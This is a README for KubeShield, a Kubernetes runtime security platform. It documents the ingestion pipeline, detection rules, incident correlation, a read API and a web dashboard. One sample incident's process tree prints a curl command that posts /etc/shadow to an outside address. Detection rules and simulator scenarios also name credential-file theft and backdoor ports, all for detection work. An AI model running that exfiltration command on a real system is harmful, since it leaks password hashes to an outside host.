# KubeShield

A Kubernetes runtime security platform, built in phases.

- **Phase 1** built the data pipeline: Falco-style security events go through an API and a
  queue into Postgres, exactly once.
- **Phase 2** teaches the pipeline what it stores. Every event gets the
  identity of the workload it came from (Deployment, namespace, node, service account),
  and a rule engine turns raw events into **detections**: a category, an attack stage, a
  score from 0 to 100 and a plain-language reason. A watcher also reports risky pod
  settings (privileged, host mounts, host network and more) as events of their own.
- **Phase 3** turns scattered detections into **incidents**. A correlator
  groups each pod's detections into sessions of activity, rebuilds the process tree behind
  them, scores the whole incident with a breakdown that adds up, and writes a plain-language
  explanation. A small read-only API and new `inspect` views show the result.
- **Phase 4** (this version) adds the **dashboard**: a Next.js web app with sign-in and
  roles that shows the incidents, each one as a story (score ruler, timeline, what to check)
  and as a process graph, in a dark and a light theme. The browser only ever talks to the
  web app; the web app's server reads the Phase 3 API with the key, which never leaves it.

```
 simulator ──HTTP──▶ ingest API ──XADD──▶ Redis Stream ──▶ worker ──────────────▶ Postgres
 (stands in          (2 API keys:         (events:raw,       1. enrich: one lookup   events
  for Falco)          origin comes         group "workers")      in workloads tables  + detections
                      from the key)                          2. run the rules
                         ▲                                   3. store event and
                         │ K8S Config: events                    detections together
                         │ (watcher key)
 kind cluster ──watch──▶ k8s watcher ──────────────────────────────────────────────▶ workloads,
 (read-only identity)    (pods, ReplicaSets; configuration checks)                    workload_containers
```

The worker never talks to Kubernetes: it reads the `workloads` tables the watcher keeps
current. Real Falco (Phase 6) will replace only the simulator.

Phase 3 sits beside that pipeline and only reads its output:

```
 Postgres                      correlator (one at a time)            Postgres                  read API (GET only)
 events + detections ──read──▶ 1. queue: detections with no outcome  incidents, links,   ──read──▶ 127.0.0.1:4100
 (never written by Phase 3)    2. per pod, in one transaction:       process trees,            inspect incidents
                                  group, tree, score, explain        risk lines, outcomes
```

## Run it

You need **Node.js 20.6 or newer**, **Docker** with the compose plugin, and for Phase 2
**kind** and **kubectl** (install both from their official sites; the scripts also look in
`~/.local/bin`). `psql`, `redis-cli` and `jq` are optional, for poking around.

```bash
git clone https://github.com/devnucleus950/kubeshield.git && cd kubeshield
npm install
npm run env:init              # creates .env with random API keys and a database password
docker compose up -d --wait   # Redis and Postgres, both healthy
npm run db:migrate            # creates the tables (safe to run again)
npm run k8s:up                # kind cluster + 4 demo workloads + the watcher's read-only login (first run: a few minutes)
npm run dev                   # ingest, worker, k8s watcher, correlator and read API (Ctrl+C stops all)
```

Within seconds the watcher reports the three risky demo pods. In a second terminal:

```bash
npm run inspect -- workloads                     # what the watcher knows: pods, owners, container IDs
npm run inspect -- detections                    # scored detections, newest first

POD=$(kubectl --context kind-kubeshield get pod -n payments -l app=payments -o jsonpath='{.items[0].metadata.name}')
npm run sim -- --scenario shell-attack --pod payments/$POD   # an attack aimed at the real pod
npm run inspect -- detections                    # now with workload payments, stage and reason
npm run inspect -- explain <event_id>            # why did this score 80?
```

Without a cluster, `npm run dev` skips the watcher with a warning and everything else works
as in Phase 1 (events are stored as `missing` or `not_applicable` instead of enriched).

Then turn an attack into an incident (Phase 3):

```bash
npm run sim -- --scenario kill-chain --pod payments/$POD   # six steps of an attack, one pod
npm run inspect -- incidents                     # one incident, score 100, four attack stages
npm run inspect -- incident <first 6+ characters of its id>
```

Then open the dashboard (Phase 4). Create the first admin once; the password is asked twice
with a hidden prompt (never a flag, so it stays out of your shell history):

```bash
npm run users:create -- --email you@example.com --role admin
npm run dev                   # now also starts the web app on http://127.0.0.1:3000
```

Open **http://127.0.0.1:3000** (use `127.0.0.1`, not `localhost`: the sign-in cookie and the
Origin check are tied to it) and sign in. The list refreshes itself every 10 seconds, so a new
`kill-chain` run appears while you watch.

To check everything at once: `npm run e2e` (Phase 1 pipeline), `npm run e2e:phase2` (the
whole Phase 2 flow against the cluster), `npm run e2e:phase3` (every Phase 3 scenario,
the rebuild check and the API) and `npm run e2e:phase4` (the whole stack plus the web app in
a real browser, with the security drills). Each uses its own database, stream prefix and ports, so
they never touch your data.

## The demo cluster

`k8s/` describes a two-node kind cluster and four deliberately chosen workloads:

| Workload | Namespace | What is wrong with it | Expected checks |
| --- | --- | --- | --- |
| `payments` | payments | Nothing: non-root, no privilege escalation, all capabilities dropped, read-only root, limits, its own service account without a token | none |
| `legacy-batch` | batch | `privileged: true` | privileged, root_or_privesc, no_limits |
| `node-agent` (DaemonSet) | platform | mounts the node's `/var/run/docker.sock`, `hostNetwork: true` | sensitive_host_path, host_namespaces |
| `old-cache` | legacy | `busybox:latest`, root, no limits, default service account with token | root_or_privesc, unpinned_image, no_limits, default_sa_token |

The exact list lives in `k8s/demo/expected-checks.json`; a test checks the manifests
against it and the Phase 2 e2e checks the running cluster against it. `payments` and
`platform` are **protected** namespaces (`PROTECTED_NAMESPACES`): detections there score 10 more.

| Command | What it does |
| --- | --- |
| `npm run k8s:up` | Creates the cluster if missing, applies namespaces, the watcher's RBAC and the demos, waits until Ready, writes the watcher kubeconfig. Safe to run again |
| `npm run k8s:down` | Deletes the cluster and the watcher kubeconfig. Safe when there is none |
| `npm run k8s:watcher-kubeconfig` | A fresh watcher login. Its token expires after **8 hours**; the watcher then logs a message naming this command |

Every script uses `--context kind-kubeshield` and refuses to run if that context does not
exist, so nothing here can touch another cluster.

## What happens to an event

1. **Ingest** rejects bodies over 1 MB (413) and checks `x-api-key` in constant time
   against two keys. `INGEST_API_KEY` is for runtime senders (Falco, the simulator);
   `INGEST_WATCHER_KEY` is for the watcher and may only send `K8S Config:` events (403
   otherwise), so a leaked watcher key cannot fake an attack. The key used decides the
   event's `origin`; nothing in the body can.
2. It validates every event, gives each a UUID and writes them to `events:raw` in one
   pipeline, with the origin. **Only after Redis confirms does it answer 202**; with Redis
   down it answers 503 with `Retry-After`.
3. The **worker** reads batches of up to 50 and normalizes them. It reads the watcher's
   `ks.pod_uid` field only on watcher events.
4. It **enriches the whole batch with one query**: the 12-character container ID Falco
   sends (or the watcher's pod UID) is looked up in `workload_containers` and `workloads`.
   Each event becomes `enriched`, `missing` (container known to Falco, not yet to the
   watcher) or `not_applicable` (no container, such as a host event). The workload details
   are **copied onto the event**: pods are disposable, investigations are not.
5. It runs the **rules** on a snapshot of the current rule set, then inserts the events
   with `ON CONFLICT (event_id) DO NOTHING RETURNING event_id` and the detections of the
   newly inserted events only, **in one transaction**. A redelivered message creates
   neither a duplicate event nor duplicate detections.
6. **Only after the commit** does it acknowledge (`XACK`) the batch.

If the rule engine throws on an event, the event is stored anyway, without detections,
with `detected_at` empty and an error naming the event and rule. Storage never depends on
the rules.

**Backfill** runs every 30 seconds in the worker (safe with several workers: `FOR UPDATE
SKIP LOCKED`). It looks `missing` events from the last 10 minutes up again and, when the
pod is now known, fills in the workload and **rescores** their detections (the
privileged-workload modifier may now apply). After 10 minutes an event stays `missing`.
It also runs the rules on events that have none yet (`detected_at` empty) once they are a
minute old.

## Incidents (Phase 3)

A single detection rarely tells the story. A shell, then `kubectl` asking about the
cluster, then a read of `/etc/shadow`, then `curl` posting it to a public address: four
detections, one attack. The **correlator** puts them together.

### How detections become an incident

1. **Work queue.** Every detection gets exactly one **outcome** row: `linked` to an incident,
   or skipped with a reason (`skipped_low`, `skipped_posture`, `skipped_suppressed`,
   `skipped_unenriched`, `skipped_cap`, `skipped_error`). A detection with no outcome is
   waiting. The correlator polls for those every 2 s (`CORRELATOR_POLL_MS`), oldest first.
2. **Sessions per pod.** A pod's detections are sorted by **event time** and cut wherever the
   pod was silent for more than `INCIDENT_QUIET_SECONDS` (900). Each stretch of activity is a
   session. A session becomes an incident only if one detection scores at least
   `INCIDENT_MIN_OPEN_SCORE` (25); otherwise its detections are `skipped_low`.
3. **Live updates.** New detections join the open session, a late detection that falls in a
   silence can **merge** two incidents (the older one survives, the newer one points to it
   with `merged_into`), and a closed incident that gets a recent late detection is **reopened**.
   A new incident soon after an earlier one on the same pod links back to it.
4. **Process tree.** The processes behind the linked detections, by container PID: who started
   what. A reused PID gets a new generation; a parent seen only as another event's parent is
   drawn `[in brackets] (inferred)`. At most 500 nodes.
5. **Risk score** (0 to 100) built from named lines in `rules/scoring.yaml`: the highest
   detection score, plus points for each extra attack stage, for stages moving forward through
   the attack order, for repeated rules and for the pod's configuration findings (privileged,
   host mounts...), capped at 100. Bands: low, medium (25), high (50), critical (75).
6. **Explanation** from fixed templates, never an AI model: title, summary, timeline, why it
   matters, what to check, and the limits of the analysis.

Configuration findings from the watcher never open an incident on their own; they add risk to
incidents on the same pod. Grouping uses only event times and the set of detections, so the
same detections always give the same incidents, whatever order they arrived in. That is what
makes `correlate:rebuild` possible.

Only one correlator runs per database (a Postgres advisory lock); a second one exits with a
clear message. It connects as the `ks_correlator` role, which can read events and detections
but cannot change them. Each pod's changes are written in one transaction, so a crash redoes
work instead of half-applying it.

### Reading an incident

```text
$ npm run inspect -- incident d52fd2e3
Incident d52fd2e3-4d53-4966-85b6-a64154d00022
Critical incident on payments/payments-7fbb7fc75c-kwwxv: possible credential theft with outbound command-and-control traffic

Pod payments/payments-7fbb7fc75c-kwwxv (Deployment payments) produced 9 detections across 4 attack stages ...

Risk 100 (critical)
  base            80  Highest detection: KS-RT-004 scored 80
  stage_spread   +24  Detections span 4 attack stages (3 beyond the first)
  progression    +10  Stages move forward through the attack order (2 forward moves)
  repeat          +6  Rules fired more than once (3 extra occurrences)
  clamp          -20  Capped at 100 (raw total 120)
  =              100

Timeline (UTC)
  2026-12-04 08:00:00  execution            KS-RT-001 Shell started in a container
      Shell bash started in payments (payments, pod payments-7fbb7fc75c-kwwxv). ...
  2026-12-04 08:00:09  credential access    KS-RT-004 Sensitive credential file read
      cat read /etc/shadow in payments (payments).
  ...
Process tree (only the processes behind its detections)
[sh] pid 1 (inferred)
└─ bash  pid 214  → KS-RT-001 (execution)
   ├─ kubectl get pods -n payments  pid 217  → KS-RT-012 (discovery)
   ├─ cat /etc/shadow  pid 220  → KS-RT-004 (credential access)
   └─ curl -s -X POST --data-binary @/etc/shadow http://203.0.113.9/x  pid 221  → KS-RT-002 (command and control), ...
```

- **The title** names the worst combination of stages it saw.
- **The risk lines add up**: start from the top line, add each one, and you get the score.
  Change the weights in `rules/scoring.yaml` (re-read every 5 s; a broken file is reported
  and the previous one kept). Existing incidents keep their numbers until they change or you
  rebuild; `logic_version` on each incident says which scoring they used.
- **The timeline** shows each rule once per moment, with how often it fired.
- **The tree** shows only what was reported, not everything that ran in the container.

`npm run inspect -- incidents [--open] [--min-score N]` lists them; `inspect -- tree <id>`
prints just the tree; `inspect -- incidents --errors` lists detections the correlator gave up
on after `CORRELATOR_MAX_ATTEMPTS` failures. An id prefix of 6 or more characters is enough.

### Read API

`npm run dev` starts it on `127.0.0.1:4100` (or alone: `npm run api`). It answers **GET only**;
everything except `/healthz` needs the key from `.env` in the `x-api-key` header.

```bash
KEY=$(grep '^API_READ_KEY=' .env | cut -d= -f2)
curl -s http://127.0.0.1:4100/healthz                                             # {"ok":true}
curl -s -H "x-api-key: $KEY" 'http://127.0.0.1:4100/v1/incidents?status=open&min_score=50&limit=20'
curl -s -H "x-api-key: $KEY" http://127.0.0.1:4100/v1/incidents/<incident id>       # everything, tree nested
```

| Endpoint | Returns |
| --- | --- |
| `GET /healthz` | `{"ok":true}`, no key, nothing else |
| `GET /v1/incidents` | Newest first: `items`, the `limit` used and `next_before`. Query: `status` (`open`/`closed`), `namespace`, `min_score`, `limit` (default 50, clamped to `API_MAX_LIMIT`), `before` (pass the previous page's `next_before`) |
| `GET /v1/incidents/:id` | The incident, its explanation, risk lines in order, linked detections (rule, stage, score, time) and the process tree as nested nodes. A merged incident returns only `{ id, merged_into }` |

Other methods get 405, a missing or wrong key 401, bad input 400 (naming the parameter, never
echoing it), an unknown id 404 and anything unexpected a generic 500 with a request id. No
CORS headers, `Cache-Control: no-store`, SELECT-only database role (`ks_api`). Text from
containers is sanitised; treat every string as plain text, never HTML.

### Rebuild

```bash
npm run correlate:rebuild                  # dry run: how a rebuild would differ from what is stored
npm run correlate:rebuild -- --apply       # stop the correlator first; asks for "yes" (or add --yes)
```

The dry run recomputes every incident from the detections into temporary tables, compares
them row for row with the stored ones (same links, scores, explanations, trees and outcomes)
and changes nothing. It should print `RESULT: zero differences`; anything else names the
incidents and fields that differ, for example after you changed `rules/scoring.yaml`. `--apply`
refuses while a correlator is running, then replaces all incident tables in one transaction.

## The dashboard (Phase 4)

```
 browser ──HTTPS-ready, same origin──▶ web app (Next.js, 127.0.0.1:3000) ──x-api-key──▶ read API (127.0.0.1:4100)
          pages, /api/incidents,        server components and route         (Phase 3, GET only)
          /api/session, /api/theme      handlers; sessions in Postgres
                                        as the ks_web role ─────────────▶ users, sessions, login_attempts, user_audit
```

### The screens

| Address | Who | What |
| --- | --- | --- |
| `/` | anyone | What KubeShield does, how it works, and a four-step demo built from a real incident (no API call) |
| `/login` | anyone | Email and password. Every failure reads "Email or password is wrong" |
| `/app/incidents` | signed in | Four tiles, the incident table with stage squares, filters in the URL (`?status=open`, `?min_score=50`), a preview of the selected row; refreshes itself |
| `/app/incidents/<id>` | signed in | The story: risk block, a score ruler whose parts add up to the score, the timeline, one paragraph, what to check, limits and the text tree |
| `/app/incidents/<id>/graph` | signed in | The process tree as a graph (Tab moves between processes, Enter shows one), the selected process, a timeline to scale; "show as text" for screen readers |
| `/app/admin/users` | admin | Add people (with a one-time password), change roles, disable, enable, sign out everywhere. Every change is audited |
| `/change-password` | signed in | Change your password (forced after a one-time password) |

Every page works in a dark and a light theme; the moon/sun button switches, and the choice is
remembered in a cookie the server reads, so pages never flash in the wrong theme.

### Users and roles

```bash
npm run users:create -- --email ana@example.com --role analyst             # hidden prompt, twice
npm run users:create -- --email vic@example.com --role viewer --generate   # prints a one-time password
npm run users:list
npm run users:disable -- --email vic@example.com                          # also ends their sessions
```

Roles are `viewer`, `analyst` and `admin`. In Phase 4 viewers and analysts see the same
screens; the difference is kept for Phase 5 (analysts will request responses, admins approve
them). Only admins see the users page; to everyone else it does not exist (404).

Passwords: 12 to 128 characters, not one of 20 very common ones; stored with Argon2id.
Sessions: a random token in an HttpOnly, SameSite=Lax cookie (only its SHA-256 is stored), ending
after 12 hours, or 2 hours without activity, or at sign-out. Five wrong passwords for one email
lock it for 15 minutes, and 20 failures from one client address within that window refuse that
address. Failures across all emails only log a warning (at 200), so one person cannot lock everyone out.

### Security notes

- The API key lives only in the web app's server environment. No `NEXT_PUBLIC_` setting
  exists, server code is marked `server-only`, and the e2e run searches the built client bundle
  for the key and checks that the browser never contacts port 4100.
- Every page and route handler checks the session and role itself; `proxy.ts` only redirects
  early. Every POST, PATCH and DELETE must carry `Origin: WEB_ORIGIN` (else 403).
- Every response carries a Content-Security-Policy with a fresh nonce per request (no inline
  scripts or styles, `frame-ancestors 'none'`, `connect-src 'self'`), `nosniff`,
  `Referrer-Policy: same-origin` and a `Permissions-Policy` turning off camera, microphone and
  location. Text from the evidence (command lines, pod names) is always rendered as text.
- The `Secure` cookie flag is set only when `WEB_ORIGIN` is `https://`: over plain HTTP on
  127.0.0.1 a browser would drop a Secure cookie and sign-in would silently fail.
- **A public deployment needs a trusted reverse proxy.** Behind one you would serve HTTPS, set
  `WEB_ORIGIN` to the public origin, and list the proxy's address in `WEB_TRUSTED_PROXIES`.
  Only then is its `X-Forwarded-For` header believed; from any other address it is ignored. On
  one machine every visitor is 127.0.0.1 and shares one per-address limit.

## Detection rules

`rules/detections.yaml` holds 20 rules: 12 for runtime activity (`KS-RT-001` to `012`:
shells, download tools, programs run from `/tmp`, credential files, the service account
token, public and backdoor-port connections, privileged launches, cron, system binaries,
`/etc` writes, Kubernetes API contact) and 8 for pod configuration (`KS-CFG-001` to `008`).

```yaml
- id: KS-RT-004
  version: 1
  name: Sensitive credential file read
  category: sensitive_file_access
  stage: credential_access          # a MITRE ATT&CK tactic, or posture
  technique: T1003.008              # only IDs checked on attack.mitre.org
  base_score: 70
  applies_to: runtime               # runtime | k8s-watch | any
  when:
    all:
      - { field: file_path, op: in_glob, value: [/etc/shadow, /etc/gshadow, /etc/sudoers, /root/.ssh/**, /home/*/.ssh/**] }
      - { not: { field: proc_name, op: in, value: [sshd] } }
  modifiers:
    - { when: { field: namespace_protected, op: eq, value: true }, add: 10, label: protected namespace }
    - { when: { field: workload_privileged, op: eq, value: true }, add: 10, label: privileged workload }
  reason: "{proc_name} read {file_path} in {workload_name} ({namespace})."
```

- **Rules are data, never code.** The operators are fixed: `eq`, `neq`, `in`, `not_in`,
  `contains`, `prefix`, `glob`, `in_glob`, `exists`, `gt`, `gte`, `lt`, `lte`,
  `is_public_ip`, `in_cidr`, combined with `all`, `any`, `not` (at most 4 levels). There is
  no regular-expression operator, on purpose: a bad regex can freeze the worker.
- **Fields come from a fixed list** (the event columns, the enrichment columns, `tags`,
  and `namespace_protected`). An unknown field, operator, placeholder or a typo makes the
  whole file invalid, and the error names the rule and the field.
- **Missing data never matches.** Use `not` to say "absent or different".
- **Score** = base + every modifier that applies, kept within 0 to 100. The
  `score_breakdown` always adds up to the final score. Severity: low 0 to 24, medium 25 to
  49, high 50 to 74, critical 75 to 100.
- **Reasons are filled safely**: values come from inside possibly compromised containers,
  so control and invisible characters are removed and each value is cut to 200 characters.
- Falco rule names are listed once, under `rule_aliases` at the top of the file. In Phase 6
  you compare them with the real Falco rules and edit only that list.
- Every rule has a test case that must fire and a near-miss that must not
  (`packages/detection/src/fixtures/`); a test fails if a rule lacks either.

**Hot reload.** The worker checks both rule files every 5 seconds. A valid edit replaces
the rules at once, without a restart; a broken one is logged with the rule and field and
ignored, and the previous rules keep running. Files are limited to 1 MB and 500 rules.

**Suppressions** (`rules/suppressions.yaml`, empty to start) are scoped, expiring
exceptions: each names its rules, a scope (at least one of namespace, workload name,
image: no global suppressions), a reason, who added it and when, and an expiry at most 90
days later. A suppressed detection is **still stored**, marked suppressed, and shown by
`inspect`. Expired entries are ignored with a warning. Suppressions are checked against
the current clock when an event is processed, so replaying old events after a suppression
expired gives unsuppressed detections. That is intended.

**Replay** shows what a rule change would do to stored events before you trust it:
`npm run inspect -- replay [--since 1h] [--rule KS-RT-004]` prints the detections that
would be added, removed or rescored (first 20 examples), and writes nothing. Add `--apply`
to write the changes in one transaction; it refuses broken rule files and never touches
the events table. Replay uses the enrichment stored on each event.

## The k8s watcher

`services/k8s-watcher` is the only part that talks to Kubernetes, with its own
**read-only** identity (`k8s/rbac/watcher.yaml`: `get`, `list`, `watch` on pods and
ReplicaSets, nothing else) and its own short-lived kubeconfig, never your admin one.

- It runs **informers** (a list, then a watch that pushes every change, with a local
  cache) for pods and ReplicaSets, and follows owner references
  (Pod → ReplicaSet → Deployment; DaemonSet, StatefulSet, Job and Node owners directly).
- It stores pods in `workloads` and their containers in `workload_containers`. Deleted
  pods get `deleted_at` and are kept, so later events still enrich. On start it marks pods
  that vanished while it was off.
- It copies an **allowlist** of fields only. It never reads environment variables,
  commands, arguments, annotations or secret and configMap volumes, which routinely hold
  passwords; a test with fake secrets proves none of them comes out.
- It runs 8 **configuration checks** on every pod add and update and reports each
  violation once, as a `K8S Config: <check>` event with the watcher key. The memory of what
  was reported (`emitted_violations`) survives restarts. On 503 or a network error it
  retries with backoff; on 400 or 403 it logs the check and drops it.
- If the Kubernetes API is unreachable it reconnects with backoff and logs each attempt;
  it never exits. A 401 or 403 means the 8-hour token expired: run
  `npm run k8s:watcher-kubeconfig`. Every minute it logs one status line.

**A trade-off to know.** Configuration checks are skipped in
`CONFIG_CHECK_SKIP_NAMESPACES` (default `kube-system,kube-public,kube-node-lease,local-path-storage`),
because kind's own components legitimately run privileged and on the host network. The
cost: a malicious privileged pod created in `kube-system` would raise no configuration
violation. Pods there are still stored, so their runtime events are still enriched and
detected. For a strict mode, set the variable to an empty value.

## Simulator

`npm run sim -- --scenario <name> [options]`

| Scenario | Events | What it models | Detections (verified) |
| --- | --- | --- | --- |
| `baseline` | 20 to 50 | Harmless low-priority noise across 3 pods | none |
| `shell-attack` | 4 | Shell, a download tool, `/etc/shadow` read, outbound connection on port 4444 | 6: KS-RT-001, 002 (twice), 004, 006, 007 |
| `privileged-container` | 1 | A container started in privileged mode | KS-RT-008 |
| `file-tamper` | 3 | A write under `/etc`, a system binary replaced, a cron file | KS-RT-011, 010, 009 |
| `burst` | 500 | One low-priority event type at high speed (100 per second by default) | none |
| `malformed` | 6 | Six invalid payloads, all rejected (400, or 413 for the oversized one) | nothing stored |

| Option | Default | Meaning |
| --- | --- | --- |
| `--pod <ns>/<name>` | | Aim at a real pod the watcher knows: its namespace, pod name, container, image and real container ID, so the events enrich like real ones. Reads `DATABASE_URL` |
| `--container-id <12 hex>` | | Use this container ID (overrides the one `--pod` found) |
| `--target` | `http://127.0.0.1:4000` | Ingest API base URL |
| `--api-key` | `INGEST_API_KEY` from `.env` | Sent as the `x-api-key` header |
| `--count` | 1 | Run the scenario this many times, each on a new pod |
| `--rate` | natural timing | Events per second (`burst` defaults to 100). The `time` in each event still shows the intended offset |
| `--seed` | random | Same seed gives the same pod names, IPs and process ids |
| `--namespace` | `production` | Kubernetes namespace written into the events |
| `--dry-run` | off | Print the events as JSON instead of sending them |

## Inspect

`npm run inspect -- <command> [options]`; add `--json` to any command.

| Command | Shows |
| --- | --- |
| `events` | Time, rule, origin, namespace and pod, workload, enrichment status. `--limit`, `--namespace`, `--pod`, `--status missing` |
| `detections` | Time, score, severity, rule, stage, workload, suppression and reason (cut to 80 characters unless `--full`). `--limit`, `--min-score`, `--stage`, `--rule`, `--suppressed` |
| `workloads` | Namespace, pod, owner, node, privileged, container IDs, live or deleted. `--namespace`, `--deleted` |
| `explain <event_id>` | One event in full, its workload, every detection with its complete score breakdown and reason |
| `replay` | See above. `--since`, `--rule`, `--dry-run` (default), `--apply` |
| `incidents` | Phase 3: id, status, score, band, namespace/pod, stages, detections, last activity. `--open`, `--min-score`, `--limit`, `--errors` |
| `incident <id>` | Title, summary, the risk lines that add up, timeline, why it matters, what to check, process tree |
| `tree <id>` | Just the process tree |

## Configuration

Everything comes from environment variables, validated at startup. A missing or malformed
value stops the process with a message naming it. `.env.example` lists every setting with
safe local defaults, and `.env` (git-ignored) is loaded with Node's `--env-file` flag.

| Variable | Default | Used by |
| --- | --- | --- |
| `INGEST_HOST`, `INGEST_PORT` | `127.0.0.1`, `4000` | ingest |
| `INGEST_API_KEY` | generated by `npm run env:init` | ingest, simulator |
| `INGEST_WATCHER_KEY` | generated by `npm run env:init` (must differ from the other key) | ingest, k8s watcher |
| `REDIS_URL` | `redis://127.0.0.1:6379` | ingest, worker |
| `DATABASE_URL` | `postgres://kubeshield:<password>@127.0.0.1:5433/kubeshield` | ingest, worker, watcher, migrate, inspect, simulator `--pod` |
| `POSTGRES_USER`, `POSTGRES_PASSWORD`, `POSTGRES_DB` | `kubeshield`, generated, `kubeshield` | docker compose |
| `STREAM_MAXLEN` | `100000` | ingest (approximate cap on the stream) |
| `WORKER_BATCH_SIZE`, `WORKER_MAX_DELIVERIES` | `50`, `5` | worker |
| `WORKER_BLOCK_MS`, `WORKER_RECLAIM_IDLE_MS`, `WORKER_RECLAIM_INTERVAL_MS` | `5000`, `60000`, `30000` | worker (optional tuning) |
| `RULES_FILE`, `SUPPRESSIONS_FILE` | `rules/detections.yaml`, `rules/suppressions.yaml` (from the repository root) | worker, inspect |
| `PROTECTED_NAMESPACES` | `payments,platform` | worker, inspect |
| `WORKER_RULES_POLL_MS`, `WORKER_BACKFILL_INTERVAL_MS` | `5000`, `30000` | worker (optional) |
| `WATCHER_KUBECONFIG` | `.kube/watcher.kubeconfig` (git-ignored) | k8s watcher |
| `INGEST_URL` | `http://127.0.0.1:4000` | k8s watcher |
| `CONFIG_CHECK_SKIP_NAMESPACES` | `kube-system,kube-public,kube-node-lease,local-path-storage` | k8s watcher |
| `CORRELATOR_DATABASE_URL` | `postgres://ks_correlator:<generated>@127.0.0.1:5433/kubeshield` | correlator, `correlate:rebuild` |
| `API_DATABASE_URL` | `postgres://ks_api:<generated>@127.0.0.1:5433/kubeshield` | read API |
| `CORRELATOR_POLL_MS`, `CORRELATOR_BATCH_SIZE` | `2000`, `200` | correlator (a full batch starts the next pass at once) |
| `CORRELATOR_WAIT_ENRICH_SECONDS`, `CORRELATOR_MAX_ATTEMPTS` | `600`, `5` | correlator (wait for enrichment; give up after 5 failures) |
| `INCIDENT_QUIET_SECONDS`, `INCIDENT_MIN_OPEN_SCORE` | `900`, `25` | correlator, rebuild |
| `INCIDENT_LINK_BACK_SECONDS`, `INCIDENT_MAX_DETECTIONS` | `3600`, `5000` | correlator, rebuild |
| `SCORING_FILE` | `rules/scoring.yaml` | correlator, rebuild |
| `API_HOST`, `API_PORT` | `127.0.0.1`, `4100` | read API (a non-loopback host is logged as a warning) |
| `API_READ_KEY` | generated by `npm run env:init` (64+ hex characters) | read API |
| `API_MAX_LIMIT` | `200` | read API |
| `WEB_HOST`, `WEB_PORT` | `127.0.0.1`, `3000` | web app (exits with a clear message if the port is taken) |
| `WEB_ORIGIN` | `http://127.0.0.1:3000` | web app (Origin check; `Secure` cookies only when it is `https://`) |
| `WEB_DATABASE_URL` | `postgres://ks_web:<generated>@127.0.0.1:5433/kubeshield` | web app, `users:*` |
| `WEB_API_URL` | `http://127.0.0.1:4100` | web app's server (where it finds the read API) |
| `SESSION_TTL_HOURS`, `SESSION_IDLE_MINUTES` | `12`, `120` | web app (absolute and idle session expiry) |
| `LOGIN_MAX_FAILURES`, `LOGIN_WINDOW_MINUTES` | `5`, `15` | web app (per-email lockout; the window is also its length) |
| `LOGIN_IP_MAX_FAILURES` | `20` | web app (failures from one client address per window) |
| `LOGIN_GLOBAL_WARN_FAILURES` | `200` | web app (failures across all emails that log a warning; blocks nobody) |
| `WEB_TRUSTED_PROXIES` | empty | web app (proxy addresses whose `X-Forwarded-For` is believed) |
| `INCIDENTS_POLL_SECONDS` | `10` | web app (incidents page refresh; paused while the tab is hidden) |
| `LOG_LEVEL` | `info` | all |

Postgres is on host port **5433** (not 5432) so it never clashes with a Postgres installed
on your machine. Redis, Postgres, ingest, the read API and the kind API server listen on
`127.0.0.1` only. `npm run db:migrate` also creates the `ks_correlator`, `ks_api` and `ks_web`
roles and sets their passwords from the URLs above. `ks_web` can touch only the four sign-in
tables; it cannot read events, detections or incidents (the web app reads those through the API).

## Commands

| Command | What it does |
| --- | --- |
| `npm run dev` | Ingest, worker, k8s watcher, correlator, read API and (with `API_READ_KEY` set) the web app |
| `npm run web` | The web app alone, in development mode (http://127.0.0.1:3000) |
| `npm run web:build`, `npm run web:start` | Production build of the web app, and serving it |
| `npm run users:create`, `users:list`, `users:disable` | Manage dashboard users (see "Users and roles") |
| `npm run db:migrate` | Applies new files from `db/migrations/` (safe to run repeatedly) |
| `npm run db:count` | Shows how many events are stored, by rule and priority |
| `npm run sim -- ...` | The simulator |
| `npm run inspect -- ...` | Look at events, detections, workloads, incidents and trees; explain; replay |
| `npm run api` | The read API alone |
| `npm run correlate:rebuild` | Compare stored incidents with a fresh computation (`-- --apply` to replace them) |
| `npm run fixtures:gen` | Regenerates the scenario fixtures in `packages/correlation/fixtures` (a test fails if they are stale) |
| `npm run k8s:up`, `k8s:down`, `k8s:watcher-kubeconfig` | The local cluster (above) |
| `npm run test:unit` | Fast tests, no Docker needed |
| `npm test` | All tests; needs `docker compose up -d`. Uses a separate `kubeshield_test` database |
| `npm run e2e` | The Phase 1 pipeline end to end, against its own database, port and stream prefix |
| `npm run e2e:phase2` | Phase 2 end to end against the kind cluster (creates it if missing) |
| `npm run e2e:phase3` | Phase 3 end to end: every scenario, the rebuild check and the API, with a 20 s quiet period |
| `npm run e2e:phase4` | The whole stack plus the web app in Chromium: every page in both themes, the graph by keyboard, polling, and the security drills (about 6 minutes) |
| `npm run build` | Type-checks every package (`tsc -b`, strict mode) |
| `npm run env:init` | Creates `.env` with generated secrets; on an existing `.env` it only adds missing keys |

## Breaking it on purpose

Every phase was tested by breaking things while the stack ran. Phase 1: a stopped or
killed worker, a Postgres or Redis outage, poison messages and a 500 per second load lost
nothing and duplicated nothing. Phase 2:

| Drill | Result |
| --- | --- |
| Kubernetes API down 30 s | Watcher logged reconnect attempts 1 to 7 (backoff to 30 s), never crashed, resumed updating workloads |
| Broken rules file | Error naming the rule and field within 3 s; old rules kept detecting; the fix applied within 2 s |
| Event before the workload is known | Events stored `missing`, enriched and rescored by backfill about 25 s after the watcher started |
| Watcher restarted three times | No new violation events; `emitted_violations` unchanged |
| Expired and 120-day suppressions | The first ignored with a warning naming it; the second rejected the file |
| Least privilege | The watcher identity cannot delete or create pods, read secrets or exec; `get secrets` is Forbidden |
| Pod deleted, then events with its old container ID | Still enriched from the retained row |

Phase 3:

| Drill | Result |
| --- | --- |
| Correlator killed (`kill -9`) halfway through 10,000 detections, then restarted | Every detection ended with exactly one outcome; no duplicate or half-written incident; same incidents as a clean run |
| A second correlator started | Exited at once with the lock message; the first kept working |
| Rebuild after the scenarios | `correlate:rebuild` dry run: zero differences |
| Broken `scoring.yaml` while running | Error logged, old scoring kept; the fix was picked up in under 5 s |
| A detection committed late, with the lowest id | Picked up and linked after detections created later had already been processed |
| A late event for a closed incident | Reopened: status open, `reopen_count` 1, explanation updated |
| One pod's processing forced to fail | After 5 attempts its detections were recorded `skipped_error` and logged; other pods carried on |
| Postgres stopped while calling the API | Generic 500s with a request id, no stack trace; recovered when Postgres returned |
| A command line with ANSI codes, newlines, a right-to-left override and `{{7*7}}` | Stored explanation and API response contain only plain, bounded, literal text |
| Writes as `ks_correlator` and `ks_api` | All refused |

Performance: 10,000 detections across 49 pods, loaded with no outcomes, were all decided
about 9 s after the correlator started.

Phase 4 (all run by `npm run e2e:phase4` against a production build, in a real Chromium):

| Drill | Result |
| --- | --- |
